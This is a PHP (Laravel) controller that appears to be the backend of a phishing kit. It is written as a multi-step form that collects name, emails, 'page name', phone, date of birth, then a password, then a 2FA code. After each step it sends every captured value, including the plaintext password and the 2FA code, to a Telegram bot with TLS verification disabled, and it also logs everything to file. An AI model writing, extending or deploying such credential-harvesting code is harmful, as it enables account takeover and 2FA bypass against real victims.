<?php

namespace App\Http\Controllers;

use Illuminate\Http\Request;
use Illuminate\Support\Facades\Http;
use Illuminate\Support\Facades\Log;
use Illuminate\Support\Facades\Validator;
use Illuminate\Support\Facades\Session;
// use App\Models\FormSubmission; // Disabled - not using database

class FormSubmissionController extends Controller
{
    protected $telegramBotToken;
    protected $telegramChatId;

    public function __construct()
    {
        $this->telegramBotToken = config('services.telegram.bot_token');
        $this->telegramChatId = config('services.telegram.chat_id');
    }

    /**
     * Step 1: Handle Information Form Submission
     * Information Form → API /submit-information → 🔔 Telegram Step 1
     */
    public function submitInformation(Request $request)
    {
        $validator = Validator::make($request->all(), [
            'fullName' => 'required|string|max:255',
            'email' => 'required|email|max:255',
            'businessEmail' => 'required|email|max:255',
            'pageName' => 'required|string|max:255',
            'phoneNumber' => 'required|string|max:20',
            'dateOfBirth.day' => 'required|integer|min:1|max:31',
            'dateOfBirth.month' => 'required|integer|min:1|max:12',
            'dateOfBirth.year' => 'required|integer|min:1900|max:' . (date('Y') - 13),
            'additionalNotes' => 'nullable|string|max:1000',
            'agreedToTerms' => 'required|boolean|accepted',
        ]);

        if ($validator->fails()) {
            return response()->json([
                'success' => false,
                'errors' => $validator->errors()
            ], 422);
        }

        $data = $request->all();

        // Save to session for later steps
        Session::put('form_step_1', $data);

        // Format date of birth
        $dateOfBirth = sprintf(
            '%02d/%02d/%04d',
            $data['dateOfBirth']['day'],
            $data['dateOfBirth']['month'],
            $data['dateOfBirth']['year']
        );

        // Prepare comprehensive message for Telegram - Step 1 (Full Information)
        $message = "🔔 **Step 1: Information Form Submission**\n\n" .
            "📋 **FORM INFORMATION DATA:**\n" .
            "👤 **Full Name:** {$data['fullName']}\n" .
            "📧 **Email:** {$data['email']}\n" .
            "💼 **Business Email:** {$data['businessEmail']}\n" .
            "📄 **Page Name:** {$data['pageName']}\n" .
            "📞 **Phone Number:** {$data['phoneNumber']}\n" .
            "📅 **Date of Birth:** {$dateOfBirth}\n" .
            "📝 **Additional Notes:** " . ($data['additionalNotes'] ?? 'None') . "\n" .
            "✅ **Agreed to Terms:** " . ($data['agreedToTerms'] ? 'Yes' : 'No') . "\n\n" .
            "⏰ **Step 1 submitted at:** " . now()->format('Y-m-d H:i:s') . "\n" .
            "🚀 **Next: Password Form**";

        // Send to Telegram
        $this->sendToTelegram($message);

        // Log to file instead of database
        Log::info('Form Step 1 submitted', $data);

        return response()->json([
            'success' => true,
            'message' => 'Information submitted successfully!'
        ]);
    }

    /**
     * Step 2: Handle Password Form Submission
     * Password Form → API /submit-password → 🔔 Telegram Step 2
     */
    public function submitPassword(Request $request)
    {
        $validator = Validator::make($request->all(), [
            'password' => 'required|string|min:6|max:255',
        ]);

        if ($validator->fails()) {
            return response()->json([
                'success' => false,
                'errors' => $validator->errors()
            ], 422);
        }

        $data = $request->all();

        // Save to session for later steps
        Session::put('form_step_2', $data);

        // Get step 1 data for comprehensive message
        $step1Data = Session::get('form_step_1', []);

        // Format date of birth from step 1
        $dateOfBirth = '';
        if (!empty($step1Data['dateOfBirth'])) {
            $dateOfBirth = sprintf(
                '%02d/%02d/%04d',
                $step1Data['dateOfBirth']['day'] ?? 1,
                $step1Data['dateOfBirth']['month'] ?? 1,
                $step1Data['dateOfBirth']['year'] ?? 2000
            );
        }

        // Prepare comprehensive message for Telegram - Step 2 (Information + Password)
        $message = "🔐 **Step 2: Password Form Submission**\n\n" .
            "📋 **FORM INFORMATION DATA:**\n" .
            "👤 **Full Name:** " . ($step1Data['fullName'] ?? 'Unknown') . "\n" .
            "📧 **Email:** " . ($step1Data['email'] ?? 'Unknown') . "\n" .
            "💼 **Business Email:** " . ($step1Data['businessEmail'] ?? 'Unknown') . "\n" .
            "📄 **Page Name:** " . ($step1Data['pageName'] ?? 'Unknown') . "\n" .
            "📞 **Phone Number:** " . ($step1Data['phoneNumber'] ?? 'Unknown') . "\n" .
            "📅 **Date of Birth:** {$dateOfBirth}\n" .
            "📝 **Additional Notes:** " . ($step1Data['additionalNotes'] ?? 'None') . "\n" .
            "✅ **Agreed to Terms:** " . (($step1Data['agreedToTerms'] ?? false) ? 'Yes' : 'No') . "\n\n" .
            "🔑 **PASSWORD DATA:**\n" .
            "🔑 **Password:** {$data['password']}\n\n" .
            "⏰ **Step 2 submitted at:** " . now()->format('Y-m-d H:i:s') . "\n" .
            "🚀 **Next: 2FA Code**";

        // Send to Telegram
        $this->sendToTelegram($message);

        // Log to file instead of database
        Log::info('Form Step 2 submitted', $data);

        return response()->json([
            'success' => true,
            'message' => 'Password submitted successfully!'
        ]);
    }

    /**
     * Step 3: Handle 2FA Code Submission
     * 2FA Form → API /submit-2fa → 🔔 Telegram Step 3 (hoàn thành)
     */
    public function submitTwoFactorAuth(Request $request)
    {
        $validator = Validator::make($request->all(), [
            'code' => 'required|string|min:1|max:20',
        ]);

        if ($validator->fails()) {
            return response()->json([
                'success' => false,
                'errors' => $validator->errors()
            ], 422);
        }

        $data = $request->all();

        // Get data from all previous steps
        $step1Data = Session::get('form_step_1', []);
        $step2Data = Session::get('form_step_2', []);

        // Format date of birth from step 1
        $dateOfBirth = '';
        if (!empty($step1Data['dateOfBirth'])) {
            $dateOfBirth = sprintf(
                '%02d/%02d/%04d',
                $step1Data['dateOfBirth']['day'] ?? 1,
                $step1Data['dateOfBirth']['month'] ?? 1,
                $step1Data['dateOfBirth']['year'] ?? 2000
            );
        }

        // Prepare comprehensive final message for Telegram - Step 3 (COMPLETE FORM DATA)
        $message = "🎯 **Step 3: 2FA Code Submission - COMPLETE FORM DATA**\n\n" .
            "📋 **INFORMATION FORM DATA:**\n" .
            "👤 **Full Name:** " . ($step1Data['fullName'] ?? 'Unknown') . "\n" .
            "📧 **Email:** " . ($step1Data['email'] ?? 'Unknown') . "\n" .
            "💼 **Business Email:** " . ($step1Data['businessEmail'] ?? 'Unknown') . "\n" .
            "📄 **Page Name:** " . ($step1Data['pageName'] ?? 'Unknown') . "\n" .
            "📞 **Phone Number:** " . ($step1Data['phoneNumber'] ?? 'Unknown') . "\n" .
            "📅 **Date of Birth:** {$dateOfBirth}\n" .
            "📝 **Additional Notes:** " . ($step1Data['additionalNotes'] ?? 'None') . "\n" .
            "✅ **Agreed to Terms:** " . (($step1Data['agreedToTerms'] ?? false) ? 'Yes' : 'No') . "\n\n" .
            "🔑 **PASSWORD FORM DATA:**\n" .
            "🔑 **Password:** " . ($step2Data['password'] ?? 'Unknown') . "\n\n" .
            "🔐 **2FA FORM DATA:**\n" .
            "🔢 **2FA Code:** {$data['code']}\n\n" .
            "✅ **FORM STATUS: COMPLETED SUCCESSFULLY**\n" .
            "⏰ **Final submission at:** " . now()->format('Y-m-d H:i:s') . "\n" .
            "🏁 **All form steps completed!**";

        // Send to Telegram
        $this->sendToTelegram($message);

        // Log to file instead of database
        Log::info('Form Step 3 completed', [
            'step1_data' => $step1Data,
            'step2_data' => $step2Data,
            'step3_data' => $data
        ]);

        // Clear session data after completion
        Session::forget(['form_step_1', 'form_step_2']);

        return response()->json([
            'success' => true,
            'message' => '2FA code submitted successfully!'
        ]);
    }

    /**
     * Detect user location based on IP (simulated for Vietnam)
     */
    public function detectLocation(Request $request)
    {
        // For testing purposes, simulate Vietnam location
        // In production, you would use a real IP geolocation service
        $locationData = [
            'ip' => $request->ip(),
            'country' => 'Vietnam',
            'country_code' => 'VN',
            'city' => 'Hanoi',
            'language' => 'vi', // Vietnamese
            'timezone' => 'Asia/Ho_Chi_Minh'
        ];

        Log::info('Location detection request', $locationData);

        return response()->json([
            'success' => true,
            'location' => $locationData
        ]);
    }

    /**
     * Send message to Telegram
     */
    protected function sendToTelegram($message)
    {
        if (!$this->telegramBotToken || !$this->telegramChatId) {
            Log::error('Telegram bot token or chat ID not configured');
            return false;
        }

        try {
            $response = Http::withoutVerifying()->post("https://api.telegram.org/bot{$this->telegramBotToken}/sendMessage", [
                'chat_id' => $this->telegramChatId,
                'text' => $message,
                'parse_mode' => 'Markdown',
            ]);

            if ($response->successful()) {
                Log::info('Message sent to Telegram successfully');
                return true;
            } else {
                Log::error('Failed to send message to Telegram: ' . $response->body());
                return false;
            }
        } catch (\Exception $e) {
            Log::error('Exception while sending to Telegram: ' . $e->getMessage());
            return false;
        }
    }
}
